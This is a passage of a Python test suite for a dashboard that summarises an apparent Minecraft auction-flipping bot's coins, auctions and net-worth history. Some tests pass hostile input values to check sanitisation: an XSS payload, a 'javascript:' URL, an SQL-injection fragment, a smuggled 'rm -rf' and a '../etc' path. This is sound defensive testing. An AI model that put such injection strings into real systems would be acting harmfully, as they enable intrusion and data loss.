               "uuid": "aaaa1111-2222", "status": "active", "price": 1000, "ends": self.now + 3600, "mine": True, "value": 900000, "priced": True}
        won = dict(bid, slot=11, name="Stick", tag="STICK", uuid="bbbb1111-2222", status="ended", price=868, value=None, priced=False, mine=None)
        support.write_panel(self.paths, "Notch", at=self.now, hold=True, bids={"at": self.now, "items": [bid, won, "junk", {"slot": "x"}]})
        view = panel.read(self.paths.saved_data, "Notch", self.now)
        self.assertIs(view["hold"], True)
        self.assertEqual([(item["name"], item["status"], item["price"], item["mine"], item["value"], item["priced"]) for item in view["bids"]["items"]],
                         [("Hyperion", "active", 1000, True, 900000, True), ("Stick", "ended", 868, None, None, False)])
        # what it would sell for where Coflnet has a price, the bid itself where it has none yet
        self.assertEqual((view["totals"]["bids"], view["totals"]["bids_count"], view["totals"]["bids_known"]), (900000 + 868, 2, True))
        # the coins that are bid are out of the purse and still the account's: they count towards its worth
        self.assertEqual(view["totals"]["bid_coins"], 1000 + 868)
        self.assertEqual(view["totals"]["total"], 87322384 + 1250000 + 900000 + 2000000 + 1868)
        beaten = dict(bid, slot=12, uuid="cccc1111-2222", price=5_000_000, mine=False)       # somebody bid more: what was bid there is not known
        support.write_panel(self.paths, "Notch", at=self.now, bids={"at": self.now, "items": [bid, beaten]})
        self.assertEqual(panel.read(self.paths.saved_data, "Notch", self.now)["totals"]["bid_coins"], 1000)
        # only a clear "true" is a hold; a list of bids that is no list is none
        for hold in ("yes", 1, None, [True]):
            support.write_panel(self.paths, "Notch", at=self.now, hold=hold, bids="many")
            view = panel.read(self.paths.saved_data, "Notch", self.now)
            self.assertEqual((view["hold"], view["bids"]), (False, None), hold)
        hostile = dict(bid, status="<script>", price=-5, ends="soon", mine="me", value=float("nan"), name="x" * 500)
        support.write_panel(self.paths, "Notch", at=self.now, bids={"at": self.now, "items": [hostile]})
        item = panel.read(self.paths.saved_data, "Notch", self.now)["bids"]["items"][0]
        self.assertEqual((item["status"], item["price"], item["ends"], item["mine"], item["value"], len(item["name"])), ("active", None, None, None, None, 80))
        merged = panel.merged([{"accounts": [view]}, {"accounts": [panel.read(self.paths.saved_data, "Notch", self.now)]}])
        self.assertEqual(merged["totals"]["bids_count"], 1)

    def test_what_the_bot_bought_and_has_not_listed_counts_at_what_it_cost(self):
        data = support.panel_data("Notch", at=self.now)
        items = data["inventory"]["items"]
        items[0].update(bought=True, paid=45_000_000)                # the Hyperion: bought for 45M, not listed yet
        items[2].update(bought=True, paid=None)                      # the axe: claimed, at a cost TPM does not know
        items[1].update(bought="yes", paid=7)                        # only a clear "true" counts
        support.write_panel(self.paths, "Notch", at=self.now, inventory=data["inventory"])
        view = panel.read(self.paths.saved_data, "Notch", self.now)
        self.assertEqual([(item["tag"], item["bought"], item["paid"]) for item in view["inventory"]["items"]],
                         [("HYPERION", True, 45_000_000), ("ENCHANTED_PAPER", False, None), ("TREECAPITATOR_AXE", True, None), ("SKYBLOCK_MENU", False, None)])
        self.assertEqual((view["totals"]["stock"], view["totals"]["stock_count"]), (45_000_000, 2))
        # the 45M left the purse and are that sword now: the worth does not dip because of the purchase
        self.assertEqual(view["totals"]["total"], 87322384 + 1250000 + 900000 + 2000000 + 45_000_000)
        self.assertEqual(view["totals"]["inventory"], 880000000)     # Coflnet's price for what can be sold: another figure, unchanged
        # a cost that is no number, or below nothing, is no cost
        for paid in ("many", -5, float("nan"), True, [1]):
            items[0].update(bought=True, paid=paid)
            support.write_panel(self.paths, "Notch", at=self.now, inventory=data["inventory"])
            self.assertEqual(panel.read(self.paths.saved_data, "Notch", self.now)["totals"]["stock"], 0, paid)
        merged = panel.merged([{"accounts": [view]}, {"accounts": [view]}])
        self.assertEqual((merged["totals"]["stock"], merged["totals"]["stock_count"]), (90_000_000, 4))
        # a purchase whose item has not been seen yet counts from the moment the game confirmed it
        items[0].update(bought=True, paid=45_000_000)
        for pending, counted in ((2_000_000, 2_000_000), (0, 0), (-5, 0), ("many", 0), (None, 0), (float("nan"), 0)):
            support.write_panel(self.paths, "Notch", at=self.now, inventory=data["inventory"], pending=pending)
            seen = panel.read(self.paths.saved_data, "Notch", self.now)
            self.assertEqual((seen["pending"], seen["totals"]["stock"]), (counted, 45_000_000 + counted), pending)

    def test_the_booster_cookie(self):
        soon = int(self.now) + 3600
        for written, read in (({"active": True, "ends": soon}, {"active": True, "ends": soon}),
                              ({"active": False, "ends": soon}, {"active": False, "ends": None}),                # none: no end to name
                              ({"active": None, "ends": None}, {"active": None, "ends": None}),                  # TPM has not found out yet
                              ({"active": "yes", "ends": "soon"}, {"active": None, "ends": None}),
                              ({"active": True, "ends": "soon"}, {"active": True, "ends": None}),
                              ({}, {"active": None, "ends": None}), (None, None), ("active", None), ([True], None)):
            support.write_panel(self.paths, "Notch", at=self.now, cookie=written)
            self.assertEqual(panel.read(self.paths.saved_data, "Notch", self.now)["cookie"], read, written)
        support.write_panel(self.paths, "Notch", at=self.now)                       # an older TPM says nothing about it
        self.assertIsNone(panel.read(self.paths.saved_data, "Notch", self.now)["cookie"])

    def test_the_rank_is_one_of_hypixels_or_none(self):
        for written, read in (("MVP+", "MVP+"), ("VIP", "VIP"), ("MVP++", "MVP++"), ("YOUTUBE", "YOUTUBE"), (None, None), ("ADMIN", None),
                              ("<b>MVP+</b>", None), ("mvp+", None), (["MVP+"], None), (5, None), ("MVP+ ", None)):
            support.write_panel(self.paths, "Notch", at=self.now, rank=written)
            self.assertEqual(panel.read(self.paths.saved_data, "Notch", self.now)["rank"], read, written)
        support.write_panel(self.paths, "Notch", at=self.now)                       # a TPM that does not say it
        self.assertIsNone(panel.read(self.paths.saved_data, "Notch", self.now)["rank"])

    def test_reads_it_and_sums_it_up(self):
        support.write_panel(self.paths, "Notch", at=self.now)
        view = panel.read(self.paths.saved_data, "Notch", self.now)
        self.assertEqual((view["name"], view["live"], view["purse"]), ("Notch", True, 87322384))
        self.assertEqual(view["slots"], {"used": 3, "max": 14, "relist": True})
        self.assertEqual([(item["slot"], item["tag"], item["count"], item["keep"], item["value"], item["key"])
                          for item in view["inventory"]["items"]],
                         [(9, "HYPERION", 1, "", 880000000, "9:aaaa1111"),
                          (10, "ENCHANTED_PAPER", 16, "a stack (sell it by hand)", 500, "10:ENCHANTE"),
                          (12, "TREECAPITATOR_AXE", 1, "", None, "12:cccc1111"),
                          (44, "SKYBLOCK_MENU", 1, "the bot needs it", None, "44:SKYBLOCK")])
        self.assertEqual([(item["name"], item["status"], item["price"], item["buyer"]) for item in view["auctions"]["items"]],
                         [("Hyperion", "active", 1250000, ""), ("Treecapitator", "sold", 900000, "Someone"),
                          ("Terminator", "expired", 2000000, "")])
        self.assertEqual(view["auctions"]["items"][0]["ends"], int(self.now) + 3600)
        # what TPM's ledger knows about an auction: its cost, its age, its cuts and its next price
        running, sold, expired = view["auctions"]["items"]
        self.assertEqual((running["paid"], running["since"], running["cuts"], running["cut"], running["hold"], running["key"]),
                         (1000000, int(self.now) - 7200, 1, 1212500, "", "dddd1111"))
        self.assertEqual((sold["paid"], sold["cuts"], sold["cut"], sold["key"]), (None, 0, None, ""))     # only a running auction can be cut
        self.assertEqual(expired["key"], "")
        self.assertEqual(view["cuts"], {"afterHours": 24, "percent": 3, "maxCuts": 3, "allowLoss": False})
        self.assertEqual(panel.cut_command(view, "dddd1111"), "/nt cut dddd1111")
        self.assertEqual(panel.cut_command(view, ["dddd1111"]), "/nt cut dddd1111")
        for nothing in ["eeee1111", "ffff1111", "", "dddd1111 /cofl x", None, 5, ["dddd1111", "eeee1111"], {"dddd1111": 1}]:
            self.assertIsNone(panel.cut_command(view, nothing), nothing)
        self.assertEqual(view["totals"], {
            "purse": 87322384, "listed": 1250000, "listed_count": 1, "sold": 900000, "sold_count": 1,
            "expired": 2000000, "expired_count": 1, "inventory": 880000000, "inventory_count": 2, "unpriced": 1,
            "auctions_known": True, "total": 87322384 + 1250000 + 900000 + 2000000,                   # without the inventory
            "bids": 0, "bids_count": 0, "bids_known": False, "bid_coins": 0,                          # TPM has not looked at its bids
            "stock": 0, "stock_count": 0})                                                            # ... and says of nothing that the bot bought it
        # "unpriced" is about prices that are still being looked up; an item Coflnet has no price for is not waiting
        self.assertEqual([item["priced"] for item in view["inventory"]["items"]], [True, True, False, True])
        data = support.panel_data(at=self.now)
        data["inventory"]["items"][2]["priced"] = True
        support.write_panel(self.paths, "Notch", at=self.now, inventory=data["inventory"])
        self.assertEqual(panel.read(self.paths.saved_data, "Notch", self.now)["totals"]["unpriced"], 0)
        self.assertEqual(view["cofl"]["main"]["minProfit"], 500000)
        self.assertEqual((view["cofl"]["whitelist"]["count"], view["cofl"]["blacklist"]["count"]), (1, 250))
        self.assertEqual(view["note"], {"at": int(self.now), "text": "Looked at the auction house: 3 auctions.", "ok": True})

    def test_all_accounts_together(self):
        support.write_panel(self.paths, "Notch", at=self.now)
        support.write_panel(self.paths, "jeb_", at=self.now - 3600, purse=1000, auctions=None, inventory=None, cofl=None, note=None)
        view = panel.overview(self.paths.saved_data, ["Notch", "jeb_", "Missing", "../etc"], self.now)
        self.assertEqual([(account["name"], account["live"]) for account in view["accounts"]], [("Notch", True), ("jeb_", False)])
        self.assertEqual((view["totals"]["purse"], view["totals"]["accounts"], view["totals"]["live"]), (87322384 + 1000, 2, 1))
        self.assertEqual(view["totals"]["total"], view["accounts"][0]["totals"]["total"] + 1000)
        self.assertFalse(view["accounts"][1]["totals"]["auctions_known"])
        money = panel.money(view)
        self.assertEqual((money["purse"], money["listed"], money["at"]), (87322384 + 1000, 1250000, int(self.now)))
        # an account whose bot is away says since when its numbers are what they are; one that is there does not
        self.assertEqual(money["per_account"][1]["at"], view["accounts"][1]["at"])
        self.assertEqual(dict(money["per_account"][1], at=0), {"name": "jeb_", "purse": 1000, "total": 1000, "live": False, "at": 0, "auctions_known": False})
        self.assertEqual((money["per_account"][0]["live"], money["per_account"][0]["at"], money["per_account"][0]["auctions_known"]), (True, None, True))
        brief = panel.cofl_brief(view)
        self.assertEqual((brief["account"], brief["whitelist"], brief["blacklist"]), ("Notch", 1, 250))
        self.assertEqual(brief["main"]["publishedAs"], "GodflipperBETA")
        self.assertNotIn("mod", brief)
        # nothing written yet: no sums and no settings, not zeros
        empty = panel.overview(self.paths.saved_data, ["Nobody"], self.now)
        self.assertEqual((empty["accounts"], empty["totals"]["purse"], empty["totals"]["total"]), ([], None, 0))
        self.assertIsNone(panel.money(empty))
        self.assertIsNone(panel.cofl_brief(empty))

    def test_missing_old_and_broken_files(self):
        saved = self.paths.saved_data
        self.assertIsNone(panel.read(saved, "Notch", self.now))                    # no folder, no file
        for name in ["../x", "a/b", "", "x" * 17, "Notch.json", None, 5]:
            self.assertIsNone(panel.file_for(saved, name), name)
        path = support.write_panel(self.paths, "Notch", at=self.now - 600)
        self.assertFalse(panel.read(saved, "Notch", self.now)["live"])             # TPM stopped writing
        self.assertFalse(panel.read(saved, "Notch", self.now - 3600)["live"])      # a clock that jumped back
        for broken in ["", "{", "[]", "null", '"text"', json.dumps({"v": 2, "at": 5}), json.dumps({"v": 1}),
                       json.dumps({"v": 1, "at": "now"}), json.dumps({"v": 1, "at": -5})]:
            path.write_text(broken)
            self.assertIsNone(panel.read(saved, "Notch", self.now), broken)
        path.write_text(json.dumps(support.panel_data(at=self.now)) + " " * panel.MAX_FILE)
        self.assertIsNone(panel.read(saved, "Notch", self.now))                    # absurdly large
        path.write_text(json.dumps({"v": 1, "at": int(self.now)}))                 # the bare minimum
        view = panel.read(saved, "Notch", self.now)
        self.assertEqual((view["purse"], view["inventory"], view["auctions"], view["cofl"], view["slots"], view["note"]),
                         (None, None, None, None, None, None))
        self.assertEqual(view["totals"]["total"], 0)

    def test_nothing_in_the_file_is_trusted(self):
        hostile = {"slot": 9, "kind": "x y<", "name": "<img src=x onerror=alert(1)>\x00\x1b[2J\u2028" + "A" * 200, "color": "zz",
                   "count": -3, "tag": "bad tag\"/../", "icon": "javascript:alert(1)", "uuid": "'; DROP", "keep": 7, "value": -1}
        data = support.panel_data(at=self.now, purse="lots", slots={"used": "x", "max": 14},
                                  note={"at": int(self.now), "text": "x\x07y" + "z" * 500, "ok": "no"})
        data["inventory"]["items"] = [hostile, "text", None, {"slot": 99, "name": "out of range"}, {"slot": 5, "name": "armour"},
                                      {"slot": 20, "name": ""}, {"slot": True, "name": "bool"},
                                      {"slot": 21, "name": "Fine", "tag": "HYPERION", "count": 2 ** 70, "value": 10 ** 20}]
        data["cuts"] = {"afterHours": "soon", "percent": 3}
        data["auctions"]["items"] = [{"slot": 3, "name": "A", "status": "<b>", "price": float("1e30"), "ends": "soon", "buyer": 5, "bin": "?",
                                      "paid": -5, "since": "x", "cuts": 10 ** 9, "cut": "cheap", "hold": "x\x00" + "y" * 500, "uuid": "<img>"},
                                     {"slot": 4, "name": "B", "status": "expired", "price": 12.6, "ends": int(self.now) + 5}]
        data["cofl"]["settings"] = {"main": {"minProfit": 1, "<script>": 2, "nested": {"a": 1}, "list": [1], "nan": float("nan"),
                                             "long": "y" * 500, "ok key": False},
                                    "mod": "text", "whitelist": {"count": "many", "items": [{"tag": "x<", "name": 5, "filter": []}, 7]}}
        (self.paths.saved_data).mkdir(parents=True, exist_ok=True)
        (self.paths.saved_data / "panel-Notch.json").write_text(json.dumps(data))
        view = panel.read(self.paths.saved_data, "Notch", self.now)
        self.assertEqual((view["purse"], view["slots"]), (None, None))
        items = view["inventory"]["items"]
        self.assertEqual([item["slot"] for item in items], [9, 21])
        bad = items[0]
        self.assertEqual((bad["kind"], bad["color"], bad["count"], bad["tag"], bad["icon"], bad["uuid"], bad["keep"], bad["value"], bad["key"]),
                         ("", "", 1, "", "", "", "", None, ""))
        self.assertEqual(len(bad["name"]), 80)
        self.assertNotRegex(bad["name"], r"[\x00-\x1f\u2028]")
        self.assertEqual((items[1]["count"], items[1]["value"], items[1]["icon"]), (1, None, "HYPERION"))
        first, second = view["auctions"]["items"]
        self.assertEqual((first["status"], first["price"], first["ends"], first["buyer"], first["bin"]), ("active", None, None, "", True))
        self.assertEqual((first["paid"], first["since"], first["cuts"], first["cut"], first["key"], len(first["hold"])), (None, None, 0, None, "", 160))
        self.assertIsNone(view["cuts"])
        self.assertEqual((second["status"], second["price"], second["ends"]), ("expired", 13, int(self.now) + 5))
        cofl = view["cofl"]
        self.assertEqual(sorted(cofl["main"]), ["long", "minProfit", "ok key"])
        self.assertEqual((len(cofl["main"]["long"]), cofl["mod"]), (160, {}))
        self.assertEqual(cofl["whitelist"], {"count": 1, "items": [{"tag": "", "name": "", "filter": {}}]})
        self.assertEqual(cofl["blacklist"], {"count": 0, "items": []})
        self.assertEqual((len(view["note"]["text"]), view["note"]["ok"]), (300, True))
        self.assertNotIn("\x07", view["note"]["text"])
        json.dumps(view, allow_nan=False)                                          # all of it can be sent as it is

    def test_only_items_that_are_there_and_free_can_be_sold(self):
        support.write_panel(self.paths, "Notch", at=self.now)
        view = panel.read(self.paths.saved_data, "Notch", self.now)
        self.assertEqual(panel.sell_command(view, "all"), "/nt sell all")
        self.assertEqual(panel.sell_command(view, ["12:cccc1111", "9:aaaa1111", "9:aaaa1111"]), "/nt sell 9:aaaa1111 12:cccc1111")
        # kept items, keys that are not in the data and anything that is not a key are left out
        self.assertEqual(panel.sell_command(view, ["10:ENCHANTE", "44:SKYBLOCK", "9:ffff0000", "9:aaaa1111 /cofl x", 9, None,
                                                   "12:cccc1111"]), "/nt sell 12:cccc1111")
        for nothing in [[], ["10:ENCHANTE"], ["9:aaaa1111; rm -rf"], "everything", None, 5, {"9:aaaa1111": True}]:
            self.assertIsNone(panel.sell_command(view, nothing), nothing)
        view["inventory"]["items"] = [item for item in view["inventory"]["items"] if item["keep"]]
        self.assertIsNone(panel.sell_command(view, "all"))

    def test_keys_match_the_ones_tpm_checks(self):
        # Panel.js: itemKey(view).replace(/[^A-Za-z0-9_]/g, '').slice(0, 8), where itemKey is the uuid or else the tag
        source = (support.REPO / "tpm" / "TPM-bot" / "Panel.js").read_text(encoding="utf-8")
        self.assertIn("return itemKey(view).replace(/[^A-Za-z0-9_]/g, '').slice(0, 8);", source)
        self.assertIn("return view.uuid || view.tag || '';", source)
        self.assertIn("const match = /^(\\d{1,2}):([A-Za-z0-9_]{1,8})$/.exec(word);", source)
        self.assertEqual(panel.fingerprint({"uuid": "aaaa1111-2222-3333", "tag": "HYPERION"}), "aaaa1111")
        self.assertEqual(panel.fingerprint({"uuid": "", "tag": "ENCHANTED_PAPER"}), "ENCHANTE")
        self.assertEqual(panel.fingerprint({"uuid": "ab-cd", "tag": "X"}), "abcd")
        self.assertEqual(panel.fingerprint({}), "")
        # and the file's name and version are the ones TPM writes
        self.assertIn("`panel-${this.name.replace(/[^A-Za-z0-9_]/g, '_')}.json`", source)
        self.assertIn("const VERSION = %d;" % panel.VERSION, source)
        self.assertEqual(panel.file_for(Path("/x"), "Notch"), Path("/x/panel-Notch.json"))


class WorthTests(unittest.TestCase):
    """What the accounts are worth, written down over time."""
    TOTALS = {"total": 1000, "purse": 400, "listed": 300, "sold": 50, "expired": 50, "inventory": 200}

    def setUp(self):
        self.home = support.make_home("units")
        self.path = self.home / "worth.json"

    def tearDown(self):
        support.cleanup(self.home)

    def test_what_ends_the_line_is_made_of_the_accounts_the_line_is_made_of(self):
        now = time.time()

        def account(total, live=True, auctions=True):
            return {"accounts": [{"live": live, "purse": total, "totals": {"total": total, "auctions_known": auctions}}], "totals": {"total": total}}

        first, second, new = worth.History(), worth.History(), worth.History()
        first.add(dict(self.TOTALS, purse=500_000_000), now - 3600)
        second.add(dict(self.TOTALS, purse=300_000_000), now - 3600)
        # one account: what its bot says, or nothing while it has not read all of it
        self.assertEqual(worth.live_total([(first, account(501_000_000))]), 501_000_000)
        self.assertIsNone(worth.live_total([(first, account(501_000_000, auctions=False))]))
        self.assertIsNone(worth.live_total([(first, account(501_000_000, live=False))]))
        self.assertEqual(worth.live_total([(new, account(7))]), 7)
        # two: their sum
        self.assertEqual(worth.live_total([(first, account(501_000_000)), (second, account(302_000_000))]), 803_000_000)
        # an account that was just added has nothing written down: it is not in the line, and what it has is not profit
        self.assertEqual(worth.live_total([(first, account(501_000_000)), (new, account(300_000_000))]), 501_000_000)
        # an account whose bot is away counts with what was written down last, not with nothing
        was = second.samples[-1]["total"]
        self.assertEqual(worth.live_total([(first, account(501_000_000)), (second, account(0, live=False))]), 501_000_000 + was)
        self.assertEqual(worth.live_total([(first, account(501_000_000)), (second, account(300_000_000, auctions=False))]), 501_000_000 + was)
        # nobody is there to say anything
        self.assertIsNone(worth.live_total([(first, account(1, live=False)), (second, account(1, live=False))]))
        self.assertIsNone(worth.live_total([(new, account(1)), (worth.History(), account(1))]))

    def test_one_sample_every_ten_minutes(self):
        book = worth.History(self.path)
        start = 1_800_000_000.0
        self.assertTrue(book.add(self.TOTALS, start))
        # purse plus everything on the auction house; the inventory is kept next to it, not in it
        self.assertEqual(book.samples, [{"t": int(start), "total": 800, "purse": 400, "auctions": 400, "inventory": 200}])
        self.assertFalse(book.add(dict(self.TOTALS, purse=5), start + 599))        # too soon
        self.assertFalse(book.add(dict(self.TOTALS, purse=5), start - 3600))       # the clock was set back
        self.assertTrue(book.add(dict(self.TOTALS, purse=500, total=5), start + 600))
        self.assertEqual([sample["total"] for sample in book.samples], [800, 900])  # worked out, not taken on trust
        # nothing is written down unless all of it is known: a sum without the purse, or without
        # the auctions, would be too low by exactly that
        whole = {"purse": 5, "listed": 1, "sold": 2, "expired": 3}
        for broken in [{}, {"purse": None}, {"purse": "many"}, {"purse": -5, "listed": float("nan")}, {"purse": True}, {"inventory": 500},
                       dict(whole, purse=None), {"purse": 5}, dict(whole, listed=None), dict(whole, sold="x"), {"listed": 7, "purse": None}]:
            self.assertFalse(book.add(broken, start + 99999), broken)
        self.assertTrue(book.add(whole, start + 1200))
        self.assertEqual(book.samples[-1], {"t": int(start) + 1200, "total": 11, "purse": 5, "auctions": 6, "inventory": 0})
        # coins that are bid are out of the purse and on the auction house: they count with the auctions
        self.assertTrue(book.add(dict(whole, bid_coins=100), start + 1800))
        self.assertEqual(book.samples[-1], {"t": int(start) + 1800, "total": 111, "purse": 5, "auctions": 106, "inventory": 0})
        self.assertTrue(book.add(dict(whole, bid_coins="many"), start + 2400))      # nonsense there is no bid, not no sample
        self.assertEqual(book.samples[-1]["total"], 11)
        # ... and so does what the bot bought and has not listed yet: a purchase moves coins, it does not lose them
        before = dict(whole, purse=1000)
        after = dict(whole, purse=400, stock=600)                                   # 600 of the purse are an item now
        self.assertTrue(book.add(before, start + 3000))
        self.assertTrue(book.add(after, start + 3600))
        self.assertEqual([sample["total"] for sample in book.samples[-2:]], [1006, 1006])
        again = worth.History(self.path)
        self.assertEqual(again.samples, book.samples)
        self.assertEqual(again.view()["samples"], book.samples)

    def test_what_older_versions_wrote_down_too_early_is_taken_out_once(self):
        day = 1_800_000_000

        def row(minutes, purse, auctions):
            return {"t": day + minutes * 60, "total": purse + auctions, "purse": purse, "auctions": auctions, "inventory": 0}

        rows = [
            row(0, 50, 0),          # a start: the purse was read, the auction house not yet
            row(10, 50, 100),
            row(20, 0, 0),          # a restart: nothing read yet
            row(30, 0, 100),        # ... then the auctions without the purse
            row(40, 55, 100),
            row(50, 55, 0), row(60, 55, 0), row(70, 55, 0),      # the auction house was not read for half an hour
            row(80, 60, 100),
            row(90, 160, 0),        # everything sold and collected: the purse has it, this one is real
            row(100, 100, 70),
            row(110, 0, 175),       # all of the purse spent on what is now listed: real as well
            row(120, 20, 160),
        ]
        self.assertEqual([(sample["t"] - day) // 60 for sample in worth.sound(rows)], [10, 40, 80, 90, 100, 110, 120])
        self.assertEqual(worth.sound([]), [])
        # an account that never had an auction, or never coins in the purse, is left alone
        self.assertEqual(worth.sound([row(0, 50, 0), row(10, 60, 0)]), [row(0, 50, 0), row(10, 60, 0)])
        self.assertEqual(worth.sound([row(0, 0, 9), row(10, 0, 9)]), [row(0, 0, 9), row(10, 0, 9)])
        # ... and so is a part that is missing next to nothing but samples from another day
        far = [row(0, 50, 100), row(24 * 60, 50, 0), row(48 * 60, 50, 100)]
        self.assertEqual(worth.sound(far), far)
        # a file of an older version is cleaned as it is read, and marked so that it happens once
        self.path.write_text(json.dumps({"samples": rows}))
        book = worth.History(self.path)
        self.assertEqual(len(book.samples), 7)
        kept = json.loads(self.path.read_text())
        self.assertEqual((kept["sound"], len(kept["samples"])), (1, 7))
        kept["samples"].append(row(130, 20, 0))                 # written by this version: taken as it is
        self.path.write_text(json.dumps(kept))
        self.assertEqual(len(worth.History(self.path).samples), 8)

    def test_old_samples_thin_out_to_one_an_hour_and_end_after_ninety_days(self):
        book = worth.History(self.path)
        start = 1_800_000_000.0
        step = 0
        for step in range(0, 100 * 86400, 600):                                    # a hundred days, every ten minutes
            book.samples.append({"t": int(start) + step, "total": step, "purse": 0, "auctions": 0, "inventory": 0})
        now = start + step
        book._thin(now)
        ages = [now - sample["t"] for sample in book.samples]
        self.assertLessEqual(max(ages), worth.KEEP)
        fine = [age for age in ages if age <= worth.FINE_FOR]
        coarse = [age for age in ages if age > worth.FINE_FOR]
        self.assertEqual(len(fine), int(worth.FINE_FOR // 600) + 1)                 # the last two days in full
        self.assertEqual(len(coarse), len({(now - age) // 3600 for age in coarse}))  # before that one per hour
        self.assertGreater(len(coarse), 24 * 80)
        self.assertEqual(book.samples, sorted(book.samples, key=lambda sample: sample["t"]))
        self.assertLessEqual(len(book.samples), worth.MAX_SAMPLES)

    def test_a_file_that_was_tampered_with(self):
        good = {"t": 1_800_000_000, "total": 5, "purse": 1, "auctions": 2, "inventory": 2}
        for content in ["", "{", "[]", json.dumps({"samples": "none"}),
                        json.dumps({"samples": [good, "text", None, {"t": 1}, dict(good, t=1_700_000_000),
                                                dict(good, t=1_800_000_600, total=-1), dict(good, t=1_800_000_700, purse="x"),
                                                dict(good, t=10 ** 12), dict(good, t=1_800_001_200, total=9)]})]:
            self.path.write_text(content)
            book = worth.History(self.path)
            if "samples\": [" in content:
                # in order, complete, believable; and the sum is purse plus auctions whatever the file claims
                # (older versions had the inventory in it)
                self.assertEqual([(sample["t"], sample["total"]) for sample in book.samples],
                                 [(1_800_000_000, 3), (1_800_001_200, 3)])
                self.assertEqual(json.loads(self.path.read_text())["sound"], 1)
            else:
                self.assertEqual(book.samples, [], content)
        self.assertEqual(worth.History(None).samples, [])
        self.assertTrue(worth.History(None).add(self.TOTALS, 1_800_000_000.0))      # no file is fine too


class TpmSourceTests(unittest.TestCase):
    """TPM's own source (tpm/). There is no JavaScript engine here to run it, so this
    checks what can be checked from the text."""
    TPM = support.REPO / "tpm"

    def sources(self):
        return sorted(self.TPM.rglob("*.js"))

    def text(self):
        return "\n".join(path.read_text(encoding="utf-8") for path in self.sources())

    def test_sources_are_well_formed(self):
        sys.path.insert(0, str(support.REPO / "tests"))
        import jscheck

        self.assertGreaterEqual(len(self.sources()), 24)
        for path in self.sources():
            self.assertNotIn("node_modules", path.parts)
            try:
                jscheck.check(path.read_text(encoding="utf-8"))
            except jscheck.JsError as exc:
                self.fail("%s: %s" % (path.relative_to(support.REPO), exc))

    def test_it_prints_the_lines_the_scheduler_reads(self):
        # detectors.py and stats.py understand TPM only through what it prints. These are
        # the pieces of those lines as they are written in TPM's source.
        text = self.text()
        for piece in ["Trying to log into ${safeIgn}", "${ign} logged in!", "${ign} kicked because ${reason} :(",
                      "What's your minecraft name", "error('There was an error:', e)",
                      "Started cofl connection!", "Cofl connection stopped", "Auction bought in ${buyspeed}ms",
                      "You purchased (.+?) for ([\\d,]+) coins!",
                      "Until you do you are using the free version", "You use the FREE version of the flip finder",
                      # what became of a flip (flow.py)
                      "is trying to purchase ${data.itemName}", "added to pipeline because ${reasons.join(' and ')}!",
                      "Can't open flips while ${currentState} :(", "Potatoed :("]:
            self.assertIn(piece, text, piece)
        from nijasc_tpm import flow

        for line, kind in [("[TPM] Notch is trying to purchase Hyperion for 900M (target 1.2B)", "offered"),
                           ("[TPM] Hyperion added to pipeline because state is listing!", "busy"),
                           ("[TPM] Can't open flips while moving :(", "away"), ("[TPM] Potatoed :(", "lost")]:
            self.assertEqual(flow.kind_of(line), {kind: 1}, line)
        for line in ["Trying to log into Notch", "Notch logged in!", "[TPM] Notch kicked because Server closed :(",
                     "What's your minecraft name (caps matter): ", "There was an error: TypeError: x"]:
            self.assertIsNotNone(detectors.detect(line), line)

    def test_speaks_the_current_protocol(self):
        compat = (self.TPM / "TPM-bot" / "Compat.js").read_text(encoding="utf-8")
        self.assertIn("const MINECRAFT_VERSION = '26.3';", compat)
        bot = (self.TPM / "TPM-bot" / "bot.js").read_text(encoding="utf-8")
        self.assertNotIn("1.8", bot)
        self.assertEqual(bot.count("version: MINECRAFT_VERSION,"), 2)            # both ways of logging in
        # Everything that depends on the protocol goes through Compat.js: nothing else writes
        # packets, reads item tags or compares the old JSON window titles.
        others = "\n".join(path.read_text(encoding="utf-8") for path in self.sources()
                           if path.name != "Compat.js" and "test" not in path.parts)
        for old in ["_client.write(", "_client.chat(", "'transaction'", '"blockId"', '{"italic":false',
                    "type !== 'chat'", "type === 'chat'", "update_sign", "window_click"]:
            self.assertNotIn(old, others, old)
        self.assertNotRegex(others, r"\.nbt\b")
        self.assertNotRegex(others, r"\bclickWindow\(")
        self.assertNotRegex(others, r"JSON\.parse\(window\.title\)")
        for helper in ("windowTitle", "isChat", "itemKind", "nbtOf", "legacyWindow", "reasonText", "clickSlot",
                       "writeSign", "sendChat", "setup"):
            self.assertRegex(compat, r"function %s\(" % helper)
            self.assertIn(helper, others, helper)                                 # and each of them is used
        package = json.loads((self.TPM / "package.json").read_text())
        self.assertIn("prismarine-chat", package["dependencies"])

    def test_libraries_for_the_version_are_named_by_commit(self):
        # No release of the libraries below TPM knows Minecraft 26.3 yet. Each one that had to
        # learn it is taken as the commit that was read and tried, as a plain archive: never
        # from a branch, which can move under a build.
        import re

        package = json.loads((self.TPM / "package.json").read_text())
        pinned = {"mineflayer": package["dependencies"]["mineflayer"],
                  "node-minecraft-protocol": package["devDependencies"]["minecraft-protocol"],
                  "prismarine-chunk": package["overrides"]["prismarine-chunk"],
                  "prismarine-physics": package["overrides"]["prismarine-physics"]}
        for name, address in pinned.items():
            self.assertRegex(address, r"^https://github\.com/PrismarineJS/%s/archive/[0-9a-f]{40}\.tar\.gz$" % name)
        # mineflayer asks for its protocol library by branch: everything gets the one named here
        self.assertEqual(package["overrides"]["minecraft-protocol"], "$minecraft-protocol")
        for spec in list(package["dependencies"].values()) + list(package["devDependencies"].values()):
            self.assertNotRegex(spec, r"^(github:|git\+|git:)", spec)
        # The data of that version: fetched by commit, refused if it is another one, and put in
        # place after every install.
        self.assertEqual(package["scripts"]["postinstall"], "bash tools/minecraft-data.sh")
        script = (self.TPM / "tools" / "minecraft-data.sh").read_text(encoding="utf-8")
        self.assertRegex(script, r'\nCOMMIT="[0-9a-f]{40}"\n')
        self.assertIn('fetch -q --depth 1 "$REPO" "$COMMIT"', script)
        self.assertIn('if [ "$got" != "$COMMIT" ]; then', script)
        self.assertLess(script.index('if [ "$got" != "$COMMIT" ]'), script.index('rm -rf "$package/minecraft-data"'))
        self.assertIn("node bin/generate_data.js", script)
        self.assertTrue(os.access(str(self.TPM / "tools" / "minecraft-data.sh"), os.X_OK))
        # The version is written in one place; the checks read it from there.
        for path in sorted((self.TPM / "test").glob("*.test.js")):
            self.assertNotRegex(path.read_text(encoding="utf-8"), r"prismarine-registry'\)\('", path.name)
        compat = (self.TPM / "TPM-bot" / "Compat.js").read_text(encoding="utf-8")
        version = re.search(r"const MINECRAFT_VERSION = '([0-9.]+)';", compat).group(1)
        self.assertIn("assert.strictEqual(VERSION, '%s');" % version,
